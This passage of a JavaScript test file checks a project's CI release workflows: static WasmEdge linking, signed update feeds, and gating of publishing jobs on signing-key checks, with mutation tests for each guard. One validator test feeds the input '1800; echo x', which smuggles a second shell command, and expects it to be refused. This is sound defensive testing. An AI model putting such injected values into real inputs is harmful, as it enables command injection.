test('every CLI target links WasmEdge in and ships no runtime beside the binary', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');

  assert.match(workflow, /target_os:\s*windows[\s\S]*runner:\s*windows-latest/);

  // Windows used to be the exception, shipping wasmedge.dll next to the exe.
  // It is not any more: all five targets restore a static prefix and link the
  // runtime into the executable. Nothing may download or stage a DLL, and
  // nothing may pass --wasmedge-path, which is what tells the bundler to put a
  // runtime in the archive.
  assert.doesNotMatch(workflow, /wasmedge\.dll/);
  assert.doesNotMatch(workflow, /WasmEdge-\$\{WASMEDGE_VERSION\}-(windows|Windows)/);
  assert.doesNotMatch(workflow, /--wasmedge-path/);

  const cliJob = workflow.slice(workflow.indexOf('  cli:'), workflow.indexOf('  cli-update-feed:'));
  assert.match(cliJob, /name:\s*Restore the static WasmEdge prefix[\s\S]*fail-on-cache-miss:\s*true/);
  assert.match(cliJob, /go-with-wasmedge\.sh build -o/);

  // GNU ld dies on the Windows link (exit 5, run 43646565818); lld links it.
  // Windows only, after the prefix is restored and before the build.
  assert.match(cliJob, /install: >-[\s\S]*?mingw-w64-x86_64-lld[\s\S]*?- name: Install Windows CLI build tools/);
  const lld = /- name: Link the Windows CLI with lld\n\s+if: matrix\.target_os == 'windows'\n\s+run: \|\n\s+printf ' -fuse-ld=lld' >> "\$\{WASMEDGE_DIR\}\/link\.flags"/;
  assert.match(cliJob, lld);
  const at = (name) => cliJob.indexOf(`- name: ${name}`);
  assert.ok(at('Restore the static WasmEdge prefix') < at('Link the Windows CLI with lld'));
  assert.ok(at('Link the Windows CLI with lld') < at('Build target SDN binary'));
});

test('the static WasmEdge cache key covers everything that shapes a prefix', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');

  // Three separate outages came from a fix that landed but never ran, because a
  // prefix built by older code stayed in the cache. The key must therefore move
  // whenever the build script, the toolchain-selection script, or the installed
  // package set (tagged by matrix.toolchain, since no hashFiles can see an
  // action's literal inputs) changes.
  // The valid tags come from the matrix itself, not a list written here — a
  // hardcoded list is the same staleness this test exists to catch, and it did
  // go stale the first time the Linux toolchain moved.
  const declared = [...workflow.matchAll(/^\s*toolchain:\s*([\w.-]+)\s*$/gm)].map((m) => m[1]);
  assert(declared.length > 0, 'no matrix entry declares a toolchain tag');
  const tags = [...new Set(declared)];

  const keys = [...workflow.matchAll(/key:\s*(wasmedge-static-[^\n]*)/g)].map((m) => m[1]);
  assert(keys.length >= 4, `expected every consumer to name the key, saw ${keys.length}`);
  for (const key of keys) {
    assert.match(key, /hashFiles\('scripts\/build-static-wasmedge\.sh', 'scripts\/wasmedge-static-env\.sh'\)/);
    const named = key.includes('matrix.toolchain') || tags.some((tag) => key.includes(tag));
    assert(named, `key names no declared toolchain (${tags.join(', ')}): ${key}`);
  }

  // Hashing the whole workflow was the previous, far too broad answer: it threw
  // away five prefixes and rebuilt LLVM on five runners for an edit to an
  // unrelated job.
  assert.doesNotMatch(workflow, /hashFiles\([^)]*beta-release-artifacts\.yml[^)]*\)/);
});

test('beta release workflow builds signed CLI update feed artifacts', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');

  assert.match(workflow, /cli-update-payloads:\s*\n\s*name:\s*Build CLI update payloads\n\s*runs-on: ubuntu-latest\n\s*needs:\s*\[beta-version, cli\]/);
  assert.match(workflow, /cli-update-feed:\s*\n\s*name:\s*Build signed CLI update feed\n\s*runs-on: ubuntu-latest\n\s*needs:\s*\[beta-version, cli-update-payloads\]/);
  assert.match(workflow, /cli-update-feed-verify:\s*\n\s*name:\s*Verify the signed CLI update feed\n\s*runs-on: ubuntu-latest\n\s*needs:\s*\[beta-version, cli-update-feed\]/);
  assert.match(workflow, /sign-cli-update-payload\.mjs/);
  assert.match(workflow, /SDN_UPDATE_SIGNING_KEY_PEM:\s*\$\{\{ secrets\.SDN_UPDATE_SIGNING_KEY_PEM \}\}/);
  assert.match(workflow, /SDN_UPDATE_KEY_ID:\s*\$\{\{ secrets\.SDN_UPDATE_KEY_ID \}\}/);
  assert.match(workflow, /SDN_UPDATE_SEQUENCE:\s*\$\{\{ github\.run_number \}\}/);
  assert.match(workflow, /build-cli-update-payload\.mjs/);
  assert.match(workflow, /build-sdn-update-feed\.js/);
  assert.match(workflow, /spacedatanetwork-update-feed-\$\{VERSION\}\.tar\.gz/);
  assert.match(workflow, /name:\s*cli-update-feed[\s\S]*path:\s*dist\/update-feed\/spacedatanetwork-update-feed-\$\{\{ needs\.beta-version\.outputs\.package_version \}\}\.tar\.gz/);
  assert.match(workflow, /name:\s*cli-update-feed[\s\S]*path:\s*dist\/update-feed/);
  assert.match(workflow, /artifact-docker-test:[\s\S]*?needs:\s*\[beta-version, ipfs, packages\]/);
  assert.match(workflow, /artifact-docker-test-container:[\s\S]*?needs:\s*\[beta-version, packages, docker\]/);
  assert.match(workflow, /artifact-docker-test-cli:[\s\S]*?needs:\s*\[beta-version, cli, sdn-js-package\]/);
  // The release names every check itself: the builds start beside Preflight
  // and the key check instead of after them, so nothing reaches the release
  // through a build any more. A dry run (publish false) skips everything that
  // writes outside the run, and only a dry run runs cli-update-feed-dry-run,
  // which the release therefore cannot need.
  const jobs = yaml.load(workflow).jobs;
  const needs = (name) => [jobs[name]?.needs ?? []].flat();
  for (const name of Object.keys(jobs)) {
    if (['release', 'published-installer-smoke', 'cli-update-feed-dry-run'].includes(name)) continue;
    assert.ok(needs('release').includes(name), `the release must need ${name}`);
  }
  assert.ok(!needs('release').includes('cli-update-feed-dry-run'), 'the release must not need the dry-run feed');
  assert.match(workflow, /- name: Check the token can publish a release\n\s+if: inputs\.publish != false\n/);
  for (const name of ['docker-manifest', 'release', 'published-installer-smoke', 'cli-update-payloads']) {
    assert.equal(jobs[name].if, 'inputs.publish != false', `${name} must be skipped by a dry run`);
  }
});

// Everything that pushes or publishes waits for Preflight AND the update
// signing key check. A run whose key is missing or untrusted, and a run from
// a branch (the update-signing Environment refuses the key check there), must
// not move `:beta`, push an image, sign one, or publish a release.
function publishingJobs(jobs) {
  const writes = [
    /docker\/login-action/,
    /docker push\b/,
    /push=true/,
    /imagetools create/,
    /cosign sign/,
    /\bgh release\b/,
    /softprops\/action-gh-release/,
    /gh api -X (?:POST|PATCH|PUT|DELETE)/,
  ];
  return Object.entries(jobs)
    .filter(([, job]) => writes.some((pattern) => pattern.test(JSON.stringify(job))))
    .map(([name]) => name);
}

// True when `name` runs only after `target` succeeded: it needs it, directly
// or through jobs that each need their next one, and every `if:` on the way
// keeps the implicit success() of its needs or names that need's success.
function waitsForSuccess(jobs, name, target, seen = new Set()) {
  if (seen.has(name)) return false;
  seen.add(name);
  const job = jobs[name];
  const condition = String(job.if ?? '');
  const statusOverride = /\b(?:always|cancelled|failure)\(\)/.test(condition);
  const requires = (need) => !statusOverride || condition.includes(`needs.${need}.result == 'success'`);
  return [job.needs ?? []].flat().some((need) => requires(need)
    && (need === target || waitsForSuccess(jobs, need, target, seen)));
}

function guardPublishing(workflow) {
  const jobs = yaml.load(workflow).jobs;
  const publishing = publishingJobs(jobs);

  // The publish probe in beta-version creates a draft release (no tag, not
  // public) and deletes it at once; it is the first job, before every check,
  // by design (a token that cannot publish stops the run in its first minute).
  const probe = jobs['beta-version'].steps.find((step) => step.name === 'Check the token can publish a release');
  assert.equal(probe.if, 'inputs.publish != false');
  assert.match(probe.run, /-F draft=true/);
  assert.match(probe.run, /trap cleanup EXIT/);
  assert.match(probe.run, /gh api -X DELETE "repos\/\$\{GITHUB_REPOSITORY\}\/releases\/\$\{probe_id\}"/);

  for (const name of ['docker-push', 'docker-manifest', 'release', 'published-installer-smoke']) {
    if (name !== 'published-installer-smoke') assert.ok(publishing.includes(name), `${name} must be found as a publishing job`);
  }
  // The jobs that push, tag or publish name both checks themselves, so no
  // change to a job between them can drop one.
  for (const name of ['docker-push', 'docker-manifest', 'release']) {
    for (const check of ['preflight', 'update-signing-check']) {
      assert.ok(needs(jobs, name).includes(check), `${name} must need ${check} directly`);
    }
  }
  for (const name of [...new Set([...publishing, 'published-installer-smoke'])]) {
    if (name === 'beta-version') continue;
    for (const check of ['preflight', 'update-signing-check']) {
      assert.ok(waitsForSuccess(jobs, name, check), `${name} must run only after ${check} succeeded`);
    }
  }
  // No job before the checks holds a registry credential: the container
  // build pulls anonymously.
  assert.doesNotMatch(JSON.stringify(jobs.docker), /login-action|DOCKERHUB_TOKEN/);

  // cli and docker-push may run without the key check only in a dry run, and
  // docker-push then logs in nowhere and pushes only to the registry on its
  // own runner.
  const keyOrDryRun = "(needs.update-signing-check.result == 'success' || inputs.publish == false)";
  for (const name of ['cli', 'docker-push']) {
    assert.ok(jobs[name].if.includes(keyOrDryRun), `${name} must require the key check unless publish is false`);
    for (const need of needs(jobs, name).filter((n) => n !== 'update-signing-check')) {
      assert.ok(jobs[name].if.includes(`needs.${need}.result == 'success'`), `${name} must require ${need}`);
    }
  }
  const pushSteps = jobs['docker-push'].steps;
  const login = pushSteps.find((step) => String(step.uses).startsWith('docker/login-action'));
  assert.equal(login.if, 'inputs.publish != false');
  const target = pushSteps.find((step) => step.id === 'target');
  assert.equal(target.env.PUSH_IMAGE, "${{ inputs.publish != false && env.IMAGE_NAME || 'localhost:5000/space-data-network' }}");
  assert.equal(jobs['docker-push'].services.registry.ports[0], '5000:5000');
  for (const [name, job] of Object.entries(jobs)) {
    if (name !== 'docker-push') assert.doesNotMatch(JSON.stringify(job), /push=true/, `${name} must push only through docker-push`);
  }

  // Nothing is pushed before the comparison with the tested image, and the
  // pushed digest is compared again before docker-manifest can tag it.
  const at = (predicate) => pushSteps.findIndex(predicate);
  const build = at((step) => step.name === 'Build the image to push');
  const before = at((step) => step.name === 'Compare the image to push with the tested image');
  const push = at((step) => step.id === 'build');
  const after = at((step) => step.name === 'Compare the pushed image with the tested image');
  assert.ok(build >= 0 && build < before && before < push && push < after, 'build, compare, push, compare again');
  assert.equal(pushSteps[build].with.load, true);
  assert.equal(pushSteps[push].with.outputs, 'type=image,name=${{ steps.target.outputs.image }},push-by-digest=true,name-canonical=true,push=true');
  for (const field of ['context', 'file', 'platforms', 'labels', 'build-args', 'cache-from']) {
    assert.equal(pushSteps[build].with[field], pushSteps[push].with[field], `the compared build and the push must share ${field}`);
  }
  for (const index of [before, after]) {
    assert.match(pushSteps[index].run, /node deployment\/release\/compare-container-images\.mjs \\\n\s+--tested "\$\{TESTED_IMAGE\}"|--tested "\$\{tested\}"/);
  }
  assert.match(pushSteps[after].run, /GITHUB_STEP_SUMMARY/);

  // `:beta` moves only after the container install and network test.
  assert.ok(needs(jobs, 'docker-manifest').includes('artifact-docker-test-container'), 'the manifest must need the container network test');
}

test('every job that pushes or publishes waits for Preflight and the update signing key check', () => {
  guardPublishing(readRepoFile('.github/workflows/beta-release-artifacts.yml'));
});

const publishingMutations = {
  // The defect this guard was written for: the push and the manifest needed
  // Preflight but not the key check.
  'image push without the key check': (w) => w.replace('    needs: [beta-version, ipfs, preflight, update-signing-check, docker]\n', '    needs: [beta-version, ipfs, preflight, docker]\n'),
  'manifest without the key check': (w) => w.replace('    needs: [beta-version, preflight, update-signing-check, docker-push, artifact-docker-test-container]\n', '    needs: [beta-version, preflight, docker-push, artifact-docker-test-container]\n'),
  'manifest without Preflight or the key check': (w) => w.replace('    needs: [beta-version, preflight, update-signing-check, docker-push, artifact-docker-test-container]\n', '    needs: [beta-version, docker-push, artifact-docker-test-container]\n'),
  'manifest before the container network test': (w) => w.replace('    needs: [beta-version, preflight, update-signing-check, docker-push, artifact-docker-test-container]\n', '    needs: [beta-version, preflight, update-signing-check, docker-push]\n'),
  'image push that ignores a refused key check': (w) => w.replace(" && (needs.update-signing-check.result == 'success' || inputs.publish == false) }}\n    strategy:\n      fail-fast: false\n      matrix:\n        include:\n          - arch: amd64", " }}\n    strategy:\n      fail-fast: false\n      matrix:\n        include:\n          - arch: amd64"),
  'manifest that runs whatever its needs did': (w) => w.replace('    needs: [beta-version, preflight, update-signing-check, docker-push, artifact-docker-test-container]\n    if: inputs.publish != false\n', '    needs: [beta-version, preflight, update-signing-check, docker-push, artifact-docker-test-container]\n    if: ${{ always() && inputs.publish != false }}\n'),
  'registry login in the container build': (w) => w.replace('      # The downloadable tarball', '      - uses: docker/login-action@v3\n        with:\n          registry: docker.io\n          username: dockerdigitalarsenal\n          password: ${{ secrets.DOCKERHUB_TOKEN }}\n      # The downloadable tarball'),
  'push before the comparison': (w) => w.replace('          load: true\n          tags: sdn-push-candidate:${{ matrix.arch }}\n', '          push: true\n          tags: sdn-push-candidate:${{ matrix.arch }}\n'),
  'image push login in a dry run': (w) => w.replace('      - uses: docker/login-action@v3\n        if: inputs.publish != false\n        with:\n          registry: ${{ env.REGISTRY }}', '      - uses: docker/login-action@v3\n        with:\n          registry: ${{ env.REGISTRY }}'),
  'release without the key check reaching it': (w) => w.replace('    needs: [beta-version, update-signing-check, preflight, ipfs,', '    needs: [beta-version, preflight, ipfs,').replace('    needs: [beta-version, preflight, update-signing-check, docker-push, artifact-docker-test-container]\n', '    needs: [beta-version, preflight, docker-push, artifact-docker-test-container]\n').replace('    needs: [beta-version, update-signing-check, ipfs, updater-wasm, wasmedge-static, cli-js-inputs]\n', '    needs: [beta-version, ipfs, updater-wasm, wasmedge-static, cli-js-inputs]\n').replace('    needs: [beta-version, ipfs, preflight, update-signing-check, docker]\n', '    needs: [beta-version, ipfs, preflight, docker]\n'),
  'CLI build that ignores a refused key check in a release': (w) => w.replace(" && (needs.update-signing-check.result == 'success' || inputs.publish == false) }}\n    defaults:", " }}\n    defaults:"),
};
for (const [name, mutate] of Object.entries(publishingMutations)) {
  test(`publishing guard rejects ${name}`, () => {
    const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');
    const changed = mutate(workflow);
    assert.notEqual(changed, workflow);
    assert.throws(() => guardPublishing(changed));
  });
}

function needs(jobs, name) {
  return [jobs[name]?.needs ?? []].flat();
}

// The dry run's feed runs the reviewed signing programs, word for word, with a
// throwaway key and its own roots file; the production key signs nothing in a
// dry run.
test('a dry run signs its update feed with a throwaway key, through the reviewed steps', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');
  const jobs = yaml.load(workflow).jobs;
  const job = jobs['cli-update-feed-dry-run'];
  assert.ok(job, 'the dry-run feed job must exist');
  assert.match(job.if, /inputs\.publish == false/);
  assert.ok(!Object.hasOwn(job, 'environment'));
  assert.doesNotMatch(JSON.stringify(job), /secrets/);
  assert.equal(job.env.DRY_RUN_ROOTS, 'dist/dry-run-update-roots.json');

  const allowedRuns = JSON.parse(readRepoFile('deployment/release/update-signing-allowed-runs.json'));
  const reviewed = (run) => run.replaceAll('deployment/release/fleet-trust-roots.json', '"${DRY_RUN_ROOTS}"');
  const step = (name) => job.steps.find((s) => s.name === name);
  for (const name of ['Build the release signal signer', 'Sign the CLI update manifests', 'Build the CLI update feed index', 'Sign the update signals', 'Pack the signed CLI update feed']) {
    const expected = reviewed(allowedRuns[name].replace(/^          /gm, '')) + '\n';
    assert.equal(step(name).run, expected, `${name} must be the reviewed step with the throwaway roots`);
  }
  // The pace of the push: the dry run signs with the window the release
  // would sign with, from the same workflow input.
  const signing = jobs['cli-update-feed'].steps.find((s) => s.name === 'Sign the update signals');
  assert.deepEqual(step('Sign the update signals').env, {ROLLOUT_WINDOW_SECONDS: signing.env.ROLLOUT_WINDOW_SECONDS});
  assert.equal(signing.env.ROLLOUT_WINDOW_SECONDS, '${{ inputs.rollout_window_seconds }}');
  const verify = jobs['cli-update-feed-verify'].steps.find((s) => s.name === 'Verify the signed CLI update feed');
  assert.equal(step('Verify the signed CLI update feed').run, reviewed(verify.run));
  const payloads = jobs['cli-update-payloads'].steps.find((s) => s.name === 'Build CLI update payloads');
  assert.equal(step('Build CLI update payloads').run, payloads.run);

  const order = ['Build CLI update payloads', 'Make a throwaway update signing key', 'Sign the CLI update manifests', 'The throwaway key signed the feed',
    'Sign the update signals', 'Verify the signed CLI update feed', 'The fleet roots refuse the throwaway-signed feed']
    .map((name) => job.steps.indexOf(step(name)));
  assert.deepEqual([...order].sort((a, b) => a - b), order);
  assert.ok(order.every((i) => i >= 0));
  assert.match(step('Make a throwaway update signing key').run, /openssl genpkey -algorithm ML-DSA-65/);
  assert.match(step('Make a throwaway update signing key').run, /is a fleet root/);
  const refuse = step('The fleet roots refuse the throwaway-signed feed').run;
  assert.match(refuse, /verify-cli-update-feed\.mjs[\s\S]*--roots deployment\/release\/fleet-trust-roots\.json[\s\S]*exit 1/);
  assert.match(refuse, /--verify-only[\s\S]*--roots deployment\/release\/fleet-trust-roots\.json[\s\S]*exit 1/);
  const upload = job.steps.find((s) => String(s.uses).startsWith('actions/upload-artifact'));
  assert.equal(upload.with['retention-days'], 1);
});

test('the first job refuses a rollout window the signer would refuse or read otherwise, before anything is signed', () => {
  const workflow = yaml.load(readRepoFile('.github/workflows/beta-release-artifacts.yml'));
  const input = workflow.on.workflow_dispatch.inputs.rollout_window_seconds;
  assert.equal(input.default, 1800);
  const job = workflow.jobs['beta-version'];
  assert.ok(!job.needs, 'beta-version must be the first job');
  const check = job.steps.find((s) => s.name === 'Check the rollout window');
  assert.ok(check, 'beta-version must check the rollout window');
  assert.deepEqual(check.env, {ROLLOUT_WINDOW_SECONDS: '${{ inputs.rollout_window_seconds }}'});
  // Every job that signs runs after beta-version.
  for (const name of ['update-signing-check', 'cli-update-feed', 'cli-update-feed-dry-run']) {
    assert.ok(needs(workflow.jobs, name).includes('beta-version') || waitsForSuccess(workflow.jobs, name, 'beta-version'), `${name} must run after beta-version`);
  }
  const run = (value) => spawnSync('bash', ['-e', '-c', check.run], {env: {PATH: process.env.PATH, ROLLOUT_WINDOW_SECONDS: value}, encoding: 'utf8'});
  for (const value of ['0', '1', '300', '1800', '86400']) {
    const result = run(value);
    assert.equal(result.status, 0, `window ${value} must pass: ${result.stdout}${result.stderr}`);
  }
  for (const value of ['', '-1', '1.5', '1e3', ' 300', '0300', '86401', '999999999999999999999', '1800; echo x']) {
    const result = run(value);
    assert.equal(result.status, 1, `window '${value}' must be refused: ${result.stdout}${result.stderr}`);
    assert.match(result.stdout, /::error::rollout_window_seconds must be/);
  }
});

test('the update feed job fails a stable release without its key, signs with the derived key id only, and verifies every manifest against the fleet roots', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');
  const jobs = splitWorkflowJobs(workflow);
  const job = jobs['cli-update-feed'];

  // A missing key is decided by check-update-signing-key.mjs, which fails a
  // stable release; the old shell check only warned, for every release.
  assert.match(job, /check-update-signing-key\.mjs[\s\S]*?--maturity "\$\{RELEASE_MATURITY\}"[\s\S]*?--roots deployment\/release\/fleet-trust-roots\.json[\s\S]*?--github-output "\$key_check"/);
  assert.doesNotMatch(job, /::warning title=Unsigned release::/);
  assert.doesNotMatch(job, /\[\[ -n "\$\{SDN_UPDATE_SIGNING_KEY_PEM:-\}" \]\]/);

  // No fallback key id: the id is the one derived from the PEM.
  assert.doesNotMatch(job, /SDN_UPDATE_KEY_ID:-/);
  assert.doesNotMatch(job, /sdn-beta-release/);
  assert.match(job, /update_key_id="\$\(sed/);
  assert.match(job, /test -n "\$update_key_id"/);
  assert.match(job, /--key-id "\$\{update_key_id\}"/);

  // A signer built in this job from the checked-out commit signs and verifies
  // every indexed signal before packing; no downloaded program runs here.
  assert.match(job, /CGO_ENABLED=0 "\$\{go_bin\}" build -trimpath \\\n\s+-o "\$RUNNER_TEMP\/sdn-signal-signer\/sdn-update-signal-signer" \.\/cmd\/sdn-update-signal-signer\n/);
  assert.match(job, /sdn-update-signal-signer" \\\n\s+--key-env SDN_UPDATE_SIGNING_KEY_PEM/);
  assert.match(job, /sdn-update-signal-signer" --verify-only[\s\S]*--roots deployment\/release\/fleet-trust-roots\.json/);
  assert.ok(job.indexOf('sdn-update-signal-signer" --verify-only') < job.indexOf('tar -czf "dist/update-feed/'));

  // Nothing another job produced is unpacked where the key is: the CLI
  // archives are unpacked in cli-update-payloads, the feed in
  // cli-update-feed-verify, and this job downloads only the payloads.
  assert.doesNotMatch(job, /tar -x|unzip|merge-multiple|pattern:|build-cli-update-payload\.mjs|verify-cli-update-feed\.mjs/);
  assert.match(job, /name: cli-update-payloads\n\s+path: dist\/update-payloads\n/);
  assert.match(jobs['cli-update-payloads'], /build-cli-update-payload\.mjs \\\n\s+--bundle-archive "\$\{archive_path\}" \\\n\s+--carrier-out-dir /);
  assert.doesNotMatch(jobs['cli-update-payloads'], /secrets\.|environment:/);

  // Every manifest is verified against the fleet roots, payloads unpacked, in
  // a job without the key, and the release waits for it.
  const verifyJob = jobs['cli-update-feed-verify'];
  assert.doesNotMatch(verifyJob, /secrets\.|environment:/);
  assert.match(verifyJob, /verify-cli-update-feed\.mjs \\\n\s+--feed-dir dist\/feed-check\/update-feed \\\n\s+--roots deployment\/release\/fleet-trust-roots\.json/);
  assert.match(jobs.release, /needs: \[[^\]]*cli-update-feed-verify/);
});

test('beta release workflow builds desktop app artifacts for every supported OS', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');

  assert.match(workflow, /desktop:\s*\n\s*name:\s*Build desktop app artifacts/);
  // The desktop app SHIPS the node, so it waits on the cli archives rather than
  // on the IPFS asset job. It no longer stages its own copy of the dashboard:
  // the node serves the one embedded in its binary (//go:embed dashboard.html),
  // and a second copy in desktop/assets/sdn-ui was the old architecture.
  assert.match(workflow, /desktop:[\s\S]*?needs:\s*\[beta-version, cli\]/);
  assert.doesNotMatch(workflow, /desktop\/assets\/sdn-ui\//);
  // macos-15 for Apple Silicon: GitHub no longer runs macos-14, and a leg on
  // an unsupported runner is cancelled before it starts (run 43639422366).
  assert.match(workflow, /target_os:\s*macos[\s\S]*runner:\s*macos-15(?!-)/);
  assert.match(workflow, /target_os:\s*macos[\s\S]*runner:\s*macos-15-intel/);
  assert.doesNotMatch(workflow, /runner:\s*macos-14\b/);
  assert.match(workflow, /target_os:\s*windows[\s\S]*runner:\s*windows-latest/);
  assert.match(workflow, /target_os:\s*linux[\s\S]*runner:\s*ubuntu-latest/);
  assert.match(workflow, /npm --prefix desktop ci/);
  // Each app carries the bundle built for its own OS and architecture.
  assert.match(workflow, /stage-node-bundle\.mjs --from/);
  assert.match(workflow, /electron-builder --publish never \$\{\{ matrix\.builder_args \}\}/);
  assert.match(workflow, /builder_args:\s*--mac dmg zip --arm64/);
  assert.match(workflow, /builder_args:\s*--mac dmg zip --x64/);
  assert.match(workflow, /builder_args:\s*--win nsis portable --x64/);
  assert.match(workflow, /builder_args:\s*--linux AppImage deb tar\.xz --x64/);
  assert.match(workflow, /name:\s*desktop-\$\{\{ matrix\.target_os \}\}/);
  assert.match(workflow, /path:\s*dist\/desktop\/\*/);
  assert.match(workflow, /needs:\s*\[[^\]]*\bdesktop\b[^\]]*\bartifact-docker-test\b[^\]]*\]\n\s+if: inputs\.publish != false/);
  assert.match(workflow, /pattern:\s*desktop-\*[\s\S]*path:\s*dist\/desktop[\s\S]*merge-multiple:\s*true/);
});

test('macos_desktop false ships a release without the macOS desktop app, and only then', () => {
  // Owner decision 2026-11-14, "Forget Apple desktop for now".
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');
  assert.match(workflow, /macos_desktop:\n\s+description: [^\n]+\n\s+required: false\n\s+type: boolean\n\s+default: true/);
  assert.match(workflow, /Forget Apple desktop for now/);
  const desktop = workflow.slice(workflow.indexOf('\n  desktop:\n'), workflow.indexOf('\n  packages:\n'));
  assert.match(desktop, /continue-on-error: \$\{\{ matrix\.experimental == true \|\| \(matrix\.target_os == 'macos' && inputs\.macos_desktop == false\) \}\}/);
  assert.match(desktop, /MACOS_DESKTOP_OFF: \$\{\{ matrix\.target_os == 'macos' && inputs\.macos_desktop == false \}\}/);
  for (const step of ['Stage the App Store Connect key', 'Build Desktop artifacts', 'Collect Desktop artifacts']) {
    const at = desktop.indexOf(`- name: ${step}\n`);
    assert.ok(at > 0, step);
    assert.match(desktop.slice(at, at + 200), /\n\s+if: [^\n]*env\.MACOS_DESKTOP_OFF != 'true'/, step);
  }
  assert.match(desktop, /- uses: actions\/upload-artifact@v4\n\s+if: env\.MACOS_DESKTOP_OFF != 'true'/);
  const release = workflow.slice(workflow.indexOf('\n  release:\n'), workflow.indexOf('\n  published-installer-smoke:\n'));
  assert.match(release, /- name: Merge the macOS update feeds into one latest-mac\.yml\n\s+if: inputs\.macos_desktop != false/);
  assert.match(release, /MACOS_DESKTOP: \$\{\{ inputs\.macos_desktop != false \}\}/);
  // The installer smoke installs the CLI (install.sh / install.ps1), never a
  // desktop installer, so it needs no macOS desktop asset.
  assert.doesNotMatch(readRepoFile('deployment/release/published-install-smoke.mjs'), /\.dmg|desktop/i);
});

test('beta release workflow smoke-tests published installers after release', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');

  assert.match(workflow, /published-installer-smoke:\s*\n\s*name:\s*Smoke published installers/);
  assert.match(workflow, /published-installer-smoke:[\s\S]*needs:\s*\[beta-version, release\]/);
  assert.match(workflow, /SDN_VERSION:\s*\$\{\{ needs\.beta-version\.outputs\.release_tag \}\}/);
  assert.match(workflow, /target_os:\s*linux[\s\S]*runner:\s*ubuntu-latest/);
  assert.match(workflow, /target_os:\s*macos[\s\S]*runner:\s*macos-15(?!-)/);
  assert.match(workflow, /target_os:\s*windows[\s\S]*runner:\s*windows-latest/);
  assert.match(workflow, /node deployment\/release\/published-install-smoke\.mjs --platform \$\{\{ matrix\.target_os \}\}/);
});

test('npm release publishing maps beta releases to the beta dist-tag', () => {
  const workflow = readRepoFile('.github/workflows/npm-publish-sdn-js.yml');

  assert.match(workflow, /beta\)/);
  assert.match(workflow, /echo "tag=beta"/);
});

test('npm publishing asks npm first and skips everything for a version it already has', () => {
  // The v1.1.0 release asked to publish sdn-js 4.0.0, already on npm, and
  // failed at the test step anyway (run 43642811010).
  const workflow = readRepoFile('.github/workflows/npm-publish-sdn-js.yml');
  const order = ['Is this version already on npm?', 'Install dependencies', 'Test', 'Build', 'Publish to npm']
    .map((name) => workflow.indexOf(`- name: ${name}\n`));
  assert.ok(order.every((at) => at > 0), `missing step: ${order}`);
  assert.deepEqual([...order].sort((a, b) => a - b), order, 'the npm check must run before install, test and build');
  const gate = "if: ${{ steps.published.outputs.already == 'false' || (github.event_name == 'workflow_dispatch' && inputs.dry_run) }}";
  for (const name of ['Install dependencies', 'Test', 'Verify helia/libp2p dependency layering', 'Build', 'Verify package contents']) {
    const step = workflow.slice(workflow.indexOf(`- name: ${name}\n`)).split('\n      - ')[0];
    assert.ok(step.includes(gate), `${name} must be skipped when the version is already on npm`);
  }
});

test('release workflows install nFPM from a pinned Go module version', () => {
  for (const workflowPath of [
    '.github/workflows/beta-release-artifacts.yml',
    '.github/workflows/release-deploy.yml'
  ]) {
    const workflow = readRepoFile(workflowPath);

    assert.match(workflow, /NFPM_VERSION:\s*v\d+\.\d+\.\d+/);
    assert.match(workflow, /go install "github\.com\/goreleaser\/nfpm\/v2\/cmd\/nfpm@\$\{NFPM_VERSION\}"/);
    assert.match(workflow, /nfpm" --version/);
    assert.doesNotMatch(workflow, /goreleaser\/nfpm\/main\/www\/docs\/install\.sh/);
  }
});

test('push packaging workflows build IPFS WebUI before packaging full-node assets', () => {
  for (const workflowPath of [
    '.github/workflows/docker-publish.yml',
    '.github/workflows/linux-vm-bundle.yml'
  ]) {
    const workflow = readRepoFile(workflowPath);

    assert.match(workflow, /working-directory:\s*webui/, `${workflowPath} must install and build webui assets`);
    assert.match(workflow, /npm ci[\s\S]*npm run build/, `${workflowPath} must build webui/build before packaging`);
  }
});

test('container publish workflow ships one Docker Hub image', () => {
  const workflow = readRepoFile('.github/workflows/docker-publish.yml');

  assert.match(workflow, /REGISTRY:\s*docker\.io/);
  assert.match(workflow, /IMAGE_NAME:\s*dockerdigitalarsenal\/space-data-network/);
  assert.match(workflow, /username:\s*dockerdigitalarsenal/);
  assert.match(workflow, /secrets\.DOCKERHUB_TOKEN/);
  assert.match(workflow, /deployment\/docker\/Dockerfile/);
  // The web UI build downloads no browser (see ipfs-deploy.sh, same three).
  const webuiStep = /- name: Build the Kubo web UI[\s\S]*?run: \|/.exec(workflow)?.[0] ?? '';
  assert.match(webuiStep, /PLAYWRIGHT_SKIP_BROWSER_DOWNLOAD: '1'/);
  assert.match(webuiStep, /PUPPETEER_SKIP_DOWNLOAD: '1'/);
  assert.match(webuiStep, /CYPRESS_INSTALL_BINARY: '0'/);
  assert.doesNotMatch(workflow, /matrix:/);
  assert.doesNotMatch(workflow, /Dockerfile\.full/);
  assert.doesNotMatch(workflow, /Dockerfile\.edge/);
  assert.doesNotMatch(workflow, /space-data-network-full/);
  assert.doesNotMatch(workflow, /space-data-network-edge/);
});

test('single Dockerfile defaults to full node and keeps edge mode as command override', () => {
  const dockerfile = readRepoFile('deployment/docker/Dockerfile');

  // The image builds the daemon through the SAME wrapper every other build
  // product uses, so the static link line has exactly one definition. It used
  // to carry a hand-written copy of the archive list, which went stale and
  // failed to link (missing libwasmedgePluginWasiLogging.a) while the CLI
  // archives built fine off the real list.
  assert.match(dockerfile, /go-with-wasmedge\.sh build -o \/out\/spacedatanetwork \.\/cmd\/spacedatanetwork/);
  assert.doesNotMatch(dockerfile, /llvm-config-16 --link-static/);
  assert.match(dockerfile, /go build -tags edge[\s\S]*-o \/out\/spacedatanetwork-edge \.\/cmd\/spacedatanetwork-edge/);
  // Fails the build rather than shipping an image that needs a runtime present.
  assert.match(dockerfile, /ldd \/out\/spacedatanetwork \| grep -qi wasmedge/);
  // The entrypoint is a thin wrapper, not the binary directly: an AOT artifact
  // is native code for the CPU that compiles it, so it cannot be baked into a
